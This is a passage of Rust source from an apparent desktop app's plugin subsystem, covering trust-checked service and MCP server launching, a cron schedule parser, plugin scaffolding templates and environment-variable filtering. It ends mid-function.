// lives in `plugin_services.rs`.

/// Checks that `id` is active for `project` and has service `service_id`, and
/// builds its launch. Re-hashes the folder, so an edit after trust refuses.
pub(crate) fn prepare_service_launch(
    paths: &Paths,
    project: Option<&Path>,
    id: &str,
    service_id: &str,
    path_env: Option<String>,
) -> Result<plugin_services::Launch, String> {
    let path_env = path_with_runtime(path_env);
    let state = PluginState::load(&paths.state_file);
    let plugins = discover(project, &paths.user_root);
    let plugin = plugins
        .iter()
        .find(|p| p.id == id && !p.shadowed)
        .ok_or_else(|| format!("No plugin \"{id}\""))?;
    let loaded = plugin.loaded.as_ref().map_err(|e| format!("Plugin \"{id}\" is invalid: {e}"))?;
    if !state.is_trusted(plugin) {
        return Err(format!(
            "Plugin \"{id}\" is not trusted. Ask the user to trust it in Settings › Plugins."
        ));
    }
    if !state.is_enabled(plugin) {
        return Err(format!("Plugin \"{id}\" is disabled"));
    }
    let index = loaded
        .manifest
        .services
        .iter()
        .position(|s| s.id == service_id)
        .ok_or_else(|| format!("Plugin \"{id}\" has no service \"{service_id}\""))?;
    let spec = &loaded.manifest.services[index];
    let cwd = project
        .map(Path::to_path_buf)
        .or_else(|| crate::dirs_home().map(PathBuf::from))
        .unwrap_or_else(|| plugin.dir.clone());
    Ok(plugin_services::Launch {
        key: plugin_services::ServiceKey {
            plugin_dir: plugin.dir.clone(),
            service_id: service_id.to_string(),
            project: project.map(Path::to_path_buf),
        },
        plugin_id: id.to_string(),
        hash: loaded.hash.clone(),
        exe: loaded.service_paths[index].clone(),
        cwd,
        ready_path: spec.ready_path.clone().unwrap_or_else(|| "/".into()),
        timeout: Duration::from_secs(spec.start_timeout_sec.unwrap_or(DEFAULT_SERVICE_TIMEOUT)),
        log_dir: paths.log_dir.clone(),
        pid_dir: Some(service_pid_dir(paths)),
        path_env,
        paths: Some(paths.clone()),
    })
}

/// Pid records of running services (inside `logs/`, which the watcher skips).
pub(crate) fn service_pid_dir(paths: &Paths) -> PathBuf {
    paths.log_dir.join("services")
}

/// The running services whose plugin is no longer active, changed (trust
/// hash differs), lost the service, or is gone: they must stop.
pub(crate) fn services_to_stop(
    paths: &Paths,
    live: &[(plugin_services::ServiceKey, String, String)],
) -> Vec<plugin_services::ServiceKey> {
    if live.is_empty() {
        return Vec::new();
    }
    let state = PluginState::load(&paths.state_file);
    let mut by_project: HashMap<Option<PathBuf>, Vec<Plugin>> = HashMap::new();
    live.iter()
        .filter(|(key, id, hash)| {
            let plugins = by_project
                .entry(key.project.clone())
                .or_insert_with(|| discover(key.project.as_deref(), &paths.user_root));
            let keep = plugins
                .iter()
                .find(|p| &p.id == id && !p.shadowed && p.dir == key.plugin_dir)
                .is_some_and(|p| {
                    state.is_active(p)
                        && p.loaded.as_ref().is_ok_and(|l| {
                            &l.hash == hash && l.manifest.services.iter().any(|s| s.id == key.service_id)
                        })
                });
            !keep
        })
        .map(|(key, _, _)| key.clone())
        .collect()
}

/// Stops (in the background) every service whose plugin was disabled,
/// untrusted, changed or removed.
fn sync_services(app: &AppHandle) {
    let live = plugin_services::known();
    if live.is_empty() {
        return;
    }
    let app = app.clone();
    std::thread::spawn(move || {
        let Ok(paths) = paths(&app) else { return };
        for key in services_to_stop(&paths, &live) {
            plugin_services::stop(&key);
        }
    });
}

// ---------------------------------------------------------------------------
// Cron (5 fields, local time)

#[derive(Debug, Clone, PartialEq)]
pub struct Cron {
    minute: u64,
    hour: u64,
    dom: u64,
    month: u64,
    dow: u64,
    dom_any: bool,
    dow_any: bool,
}

fn cron_field(field: &str, lo: u32, hi: u32) -> Result<(u64, bool), String> {
    let mut mask = 0u64;
    let any = field == "*" || field == "?";
    for part in field.split(',') {
        let (range, step) = match part.split_once('/') {
            Some((r, s)) => {
                let step: u32 = s.parse().map_err(|_| format!("bad step in \"{part}\""))?;
                if step == 0 {
                    return Err(format!("step 0 in \"{part}\""));
                }
                (r, step)
            }
            None => (part, 1),
        };
        let (start, end) = if range == "*" || range == "?" {
            (lo, hi)
        } else if let Some((a, b)) = range.split_once('-') {
            let a: u32 = a.parse().map_err(|_| format!("bad value \"{part}\""))?;
            let b: u32 = b.parse().map_err(|_| format!("bad value \"{part}\""))?;
            (a, b)
        } else {
            let v: u32 = range.parse().map_err(|_| format!("bad value \"{part}\""))?;
            (v, if part.contains('/') { hi } else { v })
        };
        if start < lo || end > hi || start > end {
            return Err(format!("\"{part}\" is outside {lo}-{hi}"));
        }
        let mut v = start;
        while v <= end {
            mask |= 1 << v;
            v += step;
        }
    }
    Ok((mask, any))
}

impl Cron {
    pub fn parse(expr: &str) -> Result<Self, String> {
        let expr = match expr.trim() {
            "@hourly" => "0 * * * *",
            "@daily" | "@midnight" => "0 0 * * *",
            "@weekly" => "0 0 * * 0",
            "@monthly" => "0 0 1 * *",
            other => other,
        };
        let fields: Vec<&str> = expr.split_whitespace().collect();
        if fields.len() != 5 {
            return Err("use 5 fields: minute hour day-of-month month day-of-week".into());
        }
        let (minute, _) = cron_field(fields[0], 0, 59)?;
        let (hour, _) = cron_field(fields[1], 0, 23)?;
        let (dom, dom_any) = cron_field(fields[2], 1, 31)?;
        let (month, _) = cron_field(fields[3], 1, 12)?;
        let (mut dow, dow_any) = cron_field(fields[4], 0, 7)?;
        if dow & (1 << 7) != 0 {
            dow = (dow & !(1 << 7)) | 1;
        }
        Ok(Self { minute, hour, dom, month, dow, dom_any, dow_any })
    }

    pub fn matches(&self, t: &LocalTime) -> bool {
        let bit = |mask: u64, v: u32| mask & (1 << v) != 0;
        if !bit(self.minute, t.minute) || !bit(self.hour, t.hour) || !bit(self.month, t.month) {
            return false;
        }
        let dom = bit(self.dom, t.mday);
        let dow = bit(self.dow, t.wday);
        match (self.dom_any, self.dow_any) {
            (true, true) => true,
            (true, false) => dow,
            (false, true) => dom,
            (false, false) => dom || dow,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq)]
pub struct LocalTime {
    pub minute: u32,
    pub hour: u32,
    pub mday: u32,
    pub month: u32,
    pub wday: u32,
}

#[cfg(unix)]
pub(crate) fn local_time(millis: i64) -> LocalTime {
    let secs = (millis / 1000) as libc::time_t;
    // SAFETY: localtime_r fills the zeroed struct we own.
    let tm = unsafe {
        let mut tm: libc::tm = std::mem::zeroed();
        libc::localtime_r(&secs, &mut tm);
        tm
    };
    LocalTime {
        minute: tm.tm_min as u32,
        hour: tm.tm_hour as u32,
        mday: tm.tm_mday as u32,
        month: tm.tm_mon as u32 + 1,
        wday: tm.tm_wday as u32,
    }
}

#[cfg(not(unix))]
pub(crate) fn local_time(millis: i64) -> LocalTime {
    let t = time::OffsetDateTime::from_unix_timestamp(millis / 1000)
        .unwrap_or(time::OffsetDateTime::UNIX_EPOCH);
    LocalTime {
        minute: t.minute() as u32,
        hour: t.hour() as u32,
        mday: t.day() as u32,
        month: u8::from(t.month()) as u32,
        wday: t.weekday().number_days_from_sunday() as u32,
    }
}

/// One schedule due this minute.
#[derive(Debug, Clone, PartialEq)]
pub(crate) enum Due {
    Command { project: Option<PathBuf>, id: String, command: String, input: Value },
    Prompt { project: Option<PathBuf>, id: String, prompt: String },
}

/// A schedule whose slot passed while the app was quit still fires, once, if
/// the slot is at most this many minutes old (the launch agent relaunches the
/// app no more than every 5 minutes).
pub(crate) const SCHEDULE_CATCH_UP_MINUTES: i64 = 10;

/// The latest minute (epoch minutes) in `now`'s catch-up window at which
/// `cron` matches and that `last` (the minute the schedule last fired) has not
/// covered yet.
fn pending_minute(cron: &Cron, last: Option<i64>, now_millis: i64) -> Option<i64> {
    let now_minute = now_millis.div_euclid(60_000);
    (0..=SCHEDULE_CATCH_UP_MINUTES)
        .map(|back| now_minute - back)
        .find(|m| cron.matches(&local_time(m * 60_000)))
        .filter(|m| last.is_none_or(|l| l < *m))
}

/// Does any active plugin have a schedule due (including a missed slot within
/// the catch-up window)? Read-only: used by the launch agent, which relaunches
/// a quit app so `schedule_tick` can fire it.
pub(crate) fn has_due_schedule(app_data: &Path, now_millis: i64) -> bool {
    let paths = Paths::under(app_data);
    let state = PluginState::load(&paths.state_file);
    let mut plugins = discover(None, &paths.user_root);
    for project in state.trust.keys().map(PathBuf::from) {
        plugins.extend(scan_root(&project_plugins_dir(&project), Scope::Project, Some(&project)));
    }
    plugins.iter().filter(|p| state.is_active(p)).any(|plugin| {
        let Ok(loaded) = &plugin.loaded else { return false };
        loaded.manifest.schedules.iter().enumerate().any(|(index, schedule)| {
            let key = format!("{}#{index}#{}", enable_key(plugin), schedule.cron);
            pending_minute(&loaded.crons[index], state.schedule_last.get(&key).copied(), now_millis)
                .is_some()
        })
    })
}

/// Claims every active schedule due now (its slot is the current local minute
/// or a missed one inside the catch-up window) that has not fired for that
/// slot (recorded in `state.schedule_last`).
pub(crate) fn claim_due(
    plugins: &[Plugin],
    state: &mut PluginState,
    now_millis: i64,
) -> Vec<Due> {
    let mut due = Vec::new();
    let active: Vec<&Plugin> = plugins.iter().filter(|p| state.is_active(p)).collect();
    for plugin in active {
        let Ok(loaded) = &plugin.loaded else { continue };
        for (index, schedule) in loaded.manifest.schedules.iter().enumerate() {
            let key = format!("{}#{index}#{}", enable_key(plugin), schedule.cron);
            let Some(minute_key) = pending_minute(
                &loaded.crons[index],
                state.schedule_last.get(&key).copied(),
                now_millis,
            ) else {
                continue;
            };
            state.schedule_last.insert(key, minute_key);
            let project = match plugin.scope {
                Scope::Project => plugin.project_root.clone(),
                Scope::User => None,
            };
            due.push(match (&schedule.command, &schedule.prompt) {
                (Some(command), _) => Due::Command {
                    project,
                    id: plugin.id.clone(),
                    command: command.clone(),
                    input: schedule.input.clone().unwrap_or_else(|| json!({})),
                },
                (None, Some(prompt)) => Due::Prompt {
                    project,
                    id: plugin.id.clone(),
                    prompt: prompt.clone(),
                },
                (None, None) => continue,
            });
        }
    }
    due
}

// ---------------------------------------------------------------------------
// Scaffolding (`plugins.new`)

const TEMPLATE_GREET: &str = r#"#!/bin/sh
# A plugin command: JSON input on stdin, JSON answer on stdout.
# stderr and the exit code go to the plugin log (plugins.logs).
input=$(cat)
[ -n "$input" ] || input='{}'
printf '{"message":"Hello from %s","input":%s}\n' "$ANTE_PLUGIN_ID" "$input"
"#;

const TEMPLATE_TEST: &str = r#"#!/bin/sh
# Runs the command the way Ante Desktop does and checks the answer.
set -eu
cd "$(dirname "$0")"
out=$(printf '{"name":"test"}' | ANTE_PLUGIN_ID=__ID__ ./bin/greet)
case "$out" in
  *'"message":"Hello from __ID__"'*) echo "ok: $out" ;;
  *) echo "unexpected output: $out" >&2; exit 1 ;;
esac
"#;

const TEMPLATE_PANEL_HTML: &str = r#"<!doctype html>
<html>
  <head>
    <meta charset="utf-8" />
    <title>__NAME__</title>
    <style>
      body { font: 13px -apple-system, system-ui, sans-serif; margin: 12px; color: #222; }
      @media (prefers-color-scheme: dark) { body { color: #ddd; background: #1c1c1c; } }
      pre { white-space: pre-wrap; }
    </style>
  </head>
  <body>
    <button id="greet">Run greet</button>
    <pre id="out">…</pre>
    <script src="panel.js"></script>
  </body>
</html>
"#;

const TEMPLATE_PANEL_JS: &str = r#"// The bridge: window.ante.call(command, input) runs this plugin's own
// commands, window.ante.context() describes where the panel is open, and
// window.ante.subscribe('refresh', fn) fires when the user presses Refresh.
const out = document.getElementById('out');

async function greet() {
  try {
    const ctx = await window.ante.context();
    const result = await window.ante.call('greet', { project: ctx.projectRoot });
    out.textContent = JSON.stringify(result, null, 2);
  } catch (error) {
    out.textContent = 'Error: ' + error;
  }
}

document.getElementById('greet').addEventListener('click', greet);
window.ante.subscribe('refresh', greet);
greet();
"#;

pub(crate) fn scaffold(plugins_dir: &Path, id: &str, template: &str) -> Result<PathBuf, String> {
    if !valid_id(id) || RESERVED_IDS.contains(&id) {
        return Err(format!("id \"{id}\" must match ^[a-z0-9][a-z0-9-]*$ (and not be \"logs\")"));
    }
    if !matches!(template, "command" | "panel" | "schedule") {
        return Err("template must be command, panel or schedule".into());
    }
    let dir = plugins_dir.join(id);
    if dir.exists() {
        return Err(format!("{} already exists", dir.display()));
    }
    let greet = json!({
        "name": "greet",
        "summary": "Says hello and echoes the input.",
        "inputSchema": {
            "type": "object",
            "properties": { "name": { "type": "string", "description": "Who to greet." } }
        },
        "run": "bin/greet"
    });
    let mut manifest = json!({
        "schemaVersion": 1,
        "id": id,
        "name": id,
        "description": format!("Scaffolded from the {template} template."),
        "commands": [greet],
    });
    match template {
        "panel" => {
            manifest["panels"] = json!([{ "id": "main", "title": id, "entry": "panel/index.html" }]);
        }
        "schedule" => {
            manifest["schedules"] = json!([{ "cron": "0 9 * * 1-5", "command": "greet", "input": { "name": "schedule" } }]);
        }
        _ => {}
    }
    std::fs::create_dir_all(dir.join("bin")).map_err(|e| e.to_string())?;
    let write = |rel: &str, text: &str, exec: bool| -> Result<(), String> {
        let path = dir.join(rel);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        std::fs::write(&path, text).map_err(|e| e.to_string())?;
        #[cfg(unix)]
        if exec {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755))
                .map_err(|e| e.to_string())?;
        }
        #[cfg(not(unix))]
        let _ = exec;
        Ok(())
    };
    let result = (|| {
        write("bin/greet", TEMPLATE_GREET, true)?;
        write("test.sh", &TEMPLATE_TEST.replace("__ID__", id), true)?;
        if template == "panel" {
            write("panel/index.html", &TEMPLATE_PANEL_HTML.replace("__NAME__", id), false)?;
            write("panel/panel.js", TEMPLATE_PANEL_JS, false)?;
        }
        let text = serde_json::to_string_pretty(&manifest).map_err(|e| e.to_string())?;
        write(MANIFEST, &format!("{text}\n"), false)
    })();
    if let Err(error) = result {
        let _ = std::fs::remove_dir_all(&dir);
        return Err(error);
    }
    Ok(dir)
}

// ---------------------------------------------------------------------------
// Skills / instructions for other modules

/// Active (valid, trusted, enabled, not shadowed) plugins for `project`
/// (None: user plugins only). `project` is canonicalized first: trust is
/// keyed by the canonical path.
pub(crate) fn active_plugins(app_data: &Path, project: Option<&Path>) -> Vec<Plugin> {
    let paths = Paths::under(app_data);
    let state = PluginState::load(&paths.state_file);
    let project =
        project.map(|p| std::fs::canonicalize(p).unwrap_or_else(|_| p.to_path_buf()));
    discover(project.as_deref(), &paths.user_root)
        .into_iter()
        .filter(|p| state.is_active(p))
        .collect()
}

/// `skills/` dirs of active plugins for `project`, as (dir, namespace).
pub(crate) fn skill_roots(app_data: &Path, project: &Path) -> Vec<(PathBuf, String)> {
    active_plugins(app_data, Some(project))
        .into_iter()
        .map(|p| (p.dir.join("skills"), p.id))
        .filter(|(dir, _)| dir.is_dir())
        .collect()
}

/// `instructions.md` of active plugins for `project`, as (id, file, plugin
/// dir). The trust hash covers the file, so an edit needs trust again.
pub(crate) fn instruction_files(app_data: &Path, project: Option<&Path>) -> Vec<(String, PathBuf, PathBuf)> {
    active_plugins(app_data, project)
        .into_iter()
        .map(|p| (p.id.clone(), p.dir.join("instructions.md"), p.dir))
        .filter(|(_, file, _)| file.is_file())
        .collect()
}

// ---------------------------------------------------------------------------
// MCP servers (G-6): Ante has no per-session MCP config, so the servers of
// active plugins are registered in Ante's USER `mcp_servers` as
// `plugin-<id>-<name>` and removed when the plugin is disabled, untrusted,
// changed or deleted. They are global while active: every Ante session sees
// them, not only sessions in the plugin's project.

pub(crate) fn mcp_server_name(plugin_id: &str, name: &str) -> String {
    format!("plugin-{plugin_id}-{name}")
}

/// Every plugin the app knows: user plugins plus those of each project with
/// trust entries (a project plugin is only active once trusted).
fn known_plugins(paths: &Paths, state: &PluginState) -> Vec<Plugin> {
    let mut plugins = discover(None, &paths.user_root);
    for project in state.trust.keys().map(PathBuf::from) {
        plugins.extend(scan_root(&project_plugins_dir(&project), Scope::Project, Some(&project)));
    }
    plugins
}

/// Whether `scan_root(root, scope, …)` would load the folder `id`: same
/// filters and per-root cap, without loading (hashing) any plugin.
fn scanned_folder(root: &Path, scope: Scope, id: &str) -> bool {
    let Ok(entries) = std::fs::read_dir(root) else { return false };
    let mut names: Vec<String> = entries
        .flatten()
        .filter(|e| e.path().is_dir())
        .filter_map(|e| e.file_name().to_str().map(str::to_string))
        .filter(|name| !name.starts_with('.'))
        .filter(|name| !(scope == Scope::User && RESERVED_IDS.contains(&name.as_str())))
        .collect();
    names.sort();
    names.truncate(MAX_PLUGINS_PER_ROOT);
    names.iter().any(|name| name == id)
}

/// The plugins [`known_plugins`] would return with this id, in the same
/// order, but loading (and hashing) only those folders. The MCP launcher
/// runs on every server start, so it must not hash every installed plugin.
fn plugin_candidates(paths: &Paths, state: &PluginState, id: &str) -> Vec<Plugin> {
    let mut out = Vec::new();
    if scanned_folder(&paths.user_root, Scope::User, id) {
        out.push(load_plugin(&paths.user_root.join(id), id, Scope::User, None));
    }
    for project in state.trust.keys().map(PathBuf::from) {
        let root = project_plugins_dir(&project);
        if scanned_folder(&root, Scope::Project, id) {
            out.push(load_plugin(&root.join(id), id, Scope::Project, Some(&project)));
        }
    }
    out
}

/// The `ante-desktop` subcommand that launches a plugin's MCP server.
pub(crate) const MCP_LAUNCHER_SUBCOMMAND: &str = "plugin-mcp";

/// Validates one `mcpServers` entry and resolves a relative `command` path
/// (`./bin/server`, `bin/server`) inside the plugin folder; bare program
/// names (`node`, `npx`) are left to PATH.
fn resolved_mcp_server(plugin: &Plugin, name: &str, server: &Value) -> Result<Value, String> {
    if !valid_id(name) {
        return Err("server names must match ^[a-z0-9][a-z0-9-]*$".to_string());
    }
    let mut server = crate::mcp::normalize_ante_server(server.clone())?;
    if let Some(command) = server.get("command").and_then(Value::as_str) {
        if command.contains('/') && !Path::new(command).is_absolute() {
            let path = resolve_inside(&plugin.dir, command.trim_start_matches("./"))?;
            server["command"] = Value::String(path_key(&path));
        }
    }
    Ok(server)
}

/// The settings entry for a command server: Ante runs `launcher plugin-mcp
/// <id> <name> <trust hash>`, which re-checks trust and the hash every time
/// it starts (see [`run_mcp_launcher`]), so a plugin edited, untrusted or
/// disabled while the app is closed cannot run from a plain `ante` session.
/// The real command, args and env stay in the (hashed) manifest. URL servers
/// run no local code and are registered as they are.
fn launcher_entry(server: Value, plugin_id: &str, name: &str, hash: &str, launcher: &Path) -> Value {
    let Value::Object(mut object) = server else { return server };
    if !object.contains_key("command") {
        return Value::Object(object);
    }
    object.remove("env");
    object.insert("command".into(), Value::String(path_key(launcher)));
    object.insert(
        "args".into(),
        json!([MCP_LAUNCHER_SUBCOMMAND, plugin_id, name, hash]),
    );
    Value::Object(object)
}

/// name → Ante server config for every active plugin's `mcpServers`.
/// Command servers go through the app's launcher (`launcher`, normally this
/// executable). Entries that fail validation are skipped and logged.
pub(crate) fn desired_mcp_servers(
    plugins: &[Plugin],
    state: &PluginState,
    log_dir: Option<&Path>,
    launcher: &Path,
) -> BTreeMap<String, Value> {
    let mut out = BTreeMap::new();
    for plugin in plugins.iter().filter(|p| state.is_active(p)) {
        let Ok(loaded) = &plugin.loaded else { continue };
        let Some(servers) = &loaded.manifest.mcp_servers else { continue };
        for (name, server) in servers {
            match resolved_mcp_server(plugin, name, server) {
                Ok(server) => {
                    out.insert(
                        mcp_server_name(&plugin.id, name),
                        launcher_entry(server, &plugin.id, name, &loaded.hash, launcher),
                    );
                }
                Err(error) => {
                    if let Some(dir) = log_dir {
                        append_log(dir, &plugin.id, &format!(
                            "[{}] mcpServers.{name} skipped: {error}\n",
                            utc_stamp(crate::session_store::now_millis())
                        ));
                    }
                }
            }
        }
    }
    out
}

/// What the launcher will exec for a registered plugin MCP server.
#[derive(Debug)]
pub(crate) struct McpLaunch {
    pub exe: PathBuf,
    pub args: Vec<String>,
    pub env: Vec<(String, String)>,
    pub plugin_id: String,
    pub plugin_dir: PathBuf,
    pub project_root: Option<PathBuf>,
}

/// Re-discovers the plugin and refuses unless it is still active (valid,
/// trusted, enabled, not shadowed) with exactly the trust hash it was
/// registered under, and the server is still a command server in it.
pub(crate) fn resolve_mcp_launch(paths: &Paths, plugin_id: &str, name: &str, hash: &str) -> Result<McpLaunch, String> {
    if !valid_id(plugin_id) || !valid_id(name) {
        return Err("invalid plugin or server name".into());
    }
    if hash.is_empty() {
        return Err("missing trust hash".into());
    }
    let state = PluginState::load(&paths.state_file);
    let candidates = plugin_candidates(paths, &state, plugin_id);
    if candidates.is_empty() {
        return Err(format!("plugin {plugin_id} is not installed"));
    }
    let matching = candidates
        .iter()
        .find(|p| p.loaded.as_ref().is_ok_and(|l| l.hash == hash));
    let Some(plugin) = matching else {
        return Err(format!(
            "plugin {plugin_id} changed since it was trusted; open Ante Desktop and review it again"
        ));
    };
    if !state.is_active(plugin) {
        return Err(format!(
            "plugin {plugin_id} is not trusted and enabled in Ante Desktop"
        ));
    }
    let Ok(loaded) = &plugin.loaded else { unreachable!("matched on a loaded hash") };
    let server = loaded
        .manifest
        .mcp_servers
        .as_ref()
        .and_then(|servers| servers.get(name))
        .ok_or_else(|| format!("plugin {plugin_id} has no MCP server named {name}"))?;
    let server = resolved_mcp_server(plugin, name, server)?;
    let exe = server
        .get("command")
        .and_then(Value::as_str)
        .ok_or_else(|| format!("{name} is not a command server"))?;
    let args = match server.get("args") {
        None | Some(Value::Null) => Vec::new(),
        Some(Value::Array(items)) => items
            .iter()
            .map(|v| v.as_str().map(str::to_string).ok_or("args must be strings"))
            .collect::<Result<_, _>>()?,
        Some(_) => return Err("args must be a list of strings".into()),
    };
    let env = match server.get("env") {
        None | Some(Value::Null) => Vec::new(),
        Some(Value::Object(map)) => map
            .iter()
            .map(|(k, v)| v.as_str().map(|v| (k.clone(), v.to_string())).ok_or("env values must be strings"))
            .collect::<Result<_, _>>()?,
        Some(_) => return Err("env must be an object of strings".into()),
    };
    Ok(McpLaunch {
        exe: PathBuf::from(exe),
        args,
        env,
        plugin_id: plugin.id.clone(),
        plugin_dir: plugin.dir.clone(),
        project_root: plugin.project_root.clone(),
    })
}

/// Names a plugin manifest's `env` map may not set on its MCP server.
///
/// This is defence in depth, not the security boundary. A trusted plugin's
/// MCP `command` may be `env`, `sh`, an absolute path or a wrapper it ships
/// (see [`resolved_mcp_server`]), so it can still set any variable itself.
/// The boundary is plugin trust (the user trusts a plugin folder by its hash)
/// plus the computer-use grant policy. What this filter does stop is the
/// manifest's declarative `env` setting this app's own variables (`ANTE_DESKTOP_`,
/// `ANTE_DESKTOP_`) or the control variables of the computer-use CLI
/// (`ante-computer`): its `ANTE_COMPUTER_` grant, pointer and executable
/// settings and the `AGENT_DESKTOP_BIN` / `ANTE_POINTER_BIN` executable
/// overrides. `ANTE_DESKTOP_` is the pre-rename prefix of both and is still
/// read by the CLI until 0.3.0, so it stays blocked too.
fn forbidden_plugin_env(key: &str) -> bool {
    let upper = key.to_ascii_uppercase();
    ["AGENT_DESKTOP_BIN", "ANTE_POINTER_BIN"].contains(&upper.as_str())
        || [
            crate::desktop_compatibility::DESKTOP_ENV_PREFIX,
            crate::desktop_compatibility::APP_ENV_PREFIX,
            "ANTE_DESKTOP_",
            "ANTE_COMPUTER_",
            "ANTE_DESKTOP_",
        ]
        .iter()
        .any(|prefix| upper.starts_with(prefix))
}

/// Extra variables a plugin MCP server gets on top of [`PASS_ENV`]: proxy,
/// CA bundle and SSH agent settings, so a server that talks to the network or
/// to git works behind a corporate proxy. Only MCP servers get these: they run
/// as long-lived tool servers of the user's own agent sessions (also outside
/// the app), whereas plugin commands and services keep the narrower list.
pub(crate) const MCP_EXTRA_ENV: [&str; 13] = [
    "HTTP_PROXY", "HTTPS_PROXY", "NO_PROXY", "ALL_PROXY",
    "http_proxy", "https_proxy", "no_proxy", "all_proxy",
    "NODE_EXTRA_CA_CERTS", "SSL_CERT_FILE", "SSL_CERT_DIR", "SSH_AUTH_SOCK",
    "REQUESTS_CA_BUNDLE",
];

/// The command the launcher execs: cleared environment, the plugin allowlist
/// ([`PASS_ENV`] plus [`MCP_EXTRA_ENV`]), runtime PATH and plugin identity,
/// then the manifest's own `env`. App tokens (`ANTE_DESKTOP_APP_TOKEN`, …) are
/// never passed on.
pub(crate) fn mcp_launch_command(launch: &McpLaunch) -> Command {
    mcp_launch_command_from(launch, |key| std::env::var_os(key))
}

fn mcp_launch_command_from(
    launch: &McpLaunch,
    parent_env: impl Fn(&str) -> Option<std::ffi::OsString>,
) -> Command {
    let mut cmd = Command::new(&launch.exe);
    cmd.args(&launch.args).env_clear();
    for key in PASS_ENV.iter().chain(MCP_EXTRA_ENV.iter()) {
        if let Some(value) = parent_env(key) {
            cmd.env(key, value);
        }
    }
    if let Some(path) = path_with_runtime(std::env::var("PATH").ok()) {
        cmd.env("PATH", path);
    }
    apply_runtime_env(&mut cmd, &launch.plugin_dir);
    cmd.env("ANTE_PLUGIN_ID", &launch.plugin_id)
        .env("ANTE_PLUGIN_DIR", &launch.plugin_dir)
        .env(
            "ANTE_PROJECT_ROOT",
            launch.project_root.as_ref().map(|p| p.as_os_str().to_owned()).unwrap_or_default(),
        );
    for (key, value) in &launch.env {
        if !forbidden_plugin_env(key) {
            cmd.env(key, value);
        }
    }
    cmd
}

/// `ante-desktop plugin-mcp <plugin-id> <server-name> <trust-hash>`: started
/// by Ante for a registered plugin MCP server. Execs the server only while
/// the plugin is still trusted with that hash; otherwise exits 1 with a
/// message on stderr (Ante shows it as the server's failure).
pub fn run_mcp_launcher(args: Vec<String>) -> i32 {
    let [plugin_id, name, hash] = args.as_slice() else {
        eprintln!("usage: ante-desktop {MCP_LAUNCHER_SUBCOMMAND} <plugin-id> <server-name> <trust-hash>");
        return 2;
    };
    let Some(app_data) = crate::onboarding::default_app_data_dir() else {
        eprintln!("ante-desktop: refusing plugin MCP server {name}: could not locate the app data folder");
        return 1;
    };
    let paths = Paths::under(&app_data);
    let launch = match resolve_mcp_launch(&paths, plugin_id, name, hash) {
        Ok(launch) => launch,
        Err(error) => {
            eprintln!("ante-desktop: refusing plugin MCP server {plugin_id}/{name}: {error}");
            return 1;
        }
    };
    let mut cmd = mcp_launch_command(&launch);
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        let error = cmd.exec();
        eprintln!("ante-desktop: could not start plugin MCP server {plugin_id}/{name}: {error}");
        1
    }
    #[cfg(not(unix))]
    {
        match cmd.status() {
            Ok(status) => status.code().unwrap_or(1),
            Err(error) => {
                eprintln!("ante-desktop: could not start plugin MCP server {plugin_id}/{name}: {error}");
                1
            }
        }
    }
}

/// One sync of plugin MCP servers into `settings` (Ante's user settings.json)
/// for `plugins` (from [`known_plugins`], discovered — and hashed — before the
/// caller took the state lock). The caller serializes state.json writes.
/// Returns a notice for the user when the file could not be edited.
pub(crate) fn sync_mcp_servers_at(
    paths: &Paths,
    settings: &Path,
    plugins: &[Plugin],
    launcher: &Path,
) -> Result<Option<String>, String> {
    let state = PluginState::load(&paths.state_file);
    let desired = desired_mcp_servers(plugins, &state, Some(&paths.log_dir), launcher);
    let (write, owned) = crate::mcp::sync_plugin_servers(settings, &desired, &state.mcp_owned)?;
    if owned != state.mcp_owned {
        let mut state = PluginState::load(&paths.state_file);
        state.mcp_owned = owned;
        state.save(&paths.state_file)?;
    }
    if write != crate::mcp::ConfigWrite::HasComments {
        return Ok(None);
    }
    // The file was left alone: name every plugin-* entry that is not what it
    // should be, including old direct-command entries that could not be
    // migrated to the launcher.
    let current = crate::mcp::read_json(settings)
        .and_then(|root| root.get("mcp_servers").cloned())
        .unwrap_or(Value::Null);
    let mut stale: Vec<&str> = desired
        .iter()
        .filter(|(name, server)| current.get(name.as_str()) != Some(*server))
        .map(|(name, _)| name.as_str())
        .collect();
    stale.extend(
        state
            .mcp_owned
            .iter()
            .filter(|name| !desired.contains_key(*name) && current.get(name.as_str()).is_some())
            .map(String::as_str),
    );
    if stale.is_empty() {
        return Ok(None);
    }
    crate::app_log::warn(
        "plugins.mcp_sync_has_comments",
        json!({ "settings": settings.display().to_string(), "stale": stale }),
    );
    let snippet = serde_json::to_string_pretty(&json!({ "mcp_servers": desired }))
        .unwrap_or_default();
    Ok(Some(format!(
        "{}: {} has comments, so plugin MCP servers were not updated ({} out of date). Add or remove the plugin-* entries manually:\n{snippet}",
        crate::mcp::HAS_COMMENTS_MESSAGE,
        settings.display(),
        stale.join(", ")
    )))
}

/// Why `exe` must not be registered as the plugin MCP launcher: a debug
/// build (target/debug, rebuilt or gone) or a Gatekeeper-translocated copy
/// (a random read-only path that disappears).
fn unusable_mcp_launcher(exe: &Path, debug_build: bool) -> Option<&'static str> {
    if debug_build {
        Some("debug build")
    } else if exe.to_string_lossy().contains("/AppTranslocation/") {
        Some("app is running from an AppTranslocation path; move it to Applications")
    } else {
        None
    }
}

/// Syncs plugin MCP servers in the background (after trust / enable / reload
/// / file changes, and at launch in release builds).
fn sync_mcp_servers(app: &AppHandle) {
    let app = app.clone();
    std::thread::spawn(move || {
        let (Ok(paths), Some(home)) = (paths(&app), crate::mcp::user_ante_home()) else { return };
        let Ok(launcher) = std::env::current_exe() else { return };
        // Never point Ante's settings at a binary that will not be there
        // later; whatever is registered now stays as it is.
        if let Some(reason) = unusable_mcp_launcher(&launcher, cfg!(debug_assertions)) {
            crate::app_log::warn(
                "plugins.mcp_sync_skipped",
                json!({ "reason": reason, "exe": launcher.display().to_string() }),
            );
            return;
        }
        let service = app.state::<PluginService>();
        let plugins = known_plugins(&paths, &PluginState::load(&paths.state_file));
        let result = {
            let _guard = service.state_lock.lock().unwrap();
            sync_mcp_servers_at(&paths, &home.join("settings.json"), &plugins, &launcher)
        };
        let notice = match result {
            Ok(notice) => notice,
            Err(error) => Some(format!("Could not update plugin MCP servers: {error}")),
        };
        let changed = *service.mcp_notice.lock().unwrap() != notice;
        *service.mcp_notice.lock().unwrap() = notice;
        if changed {
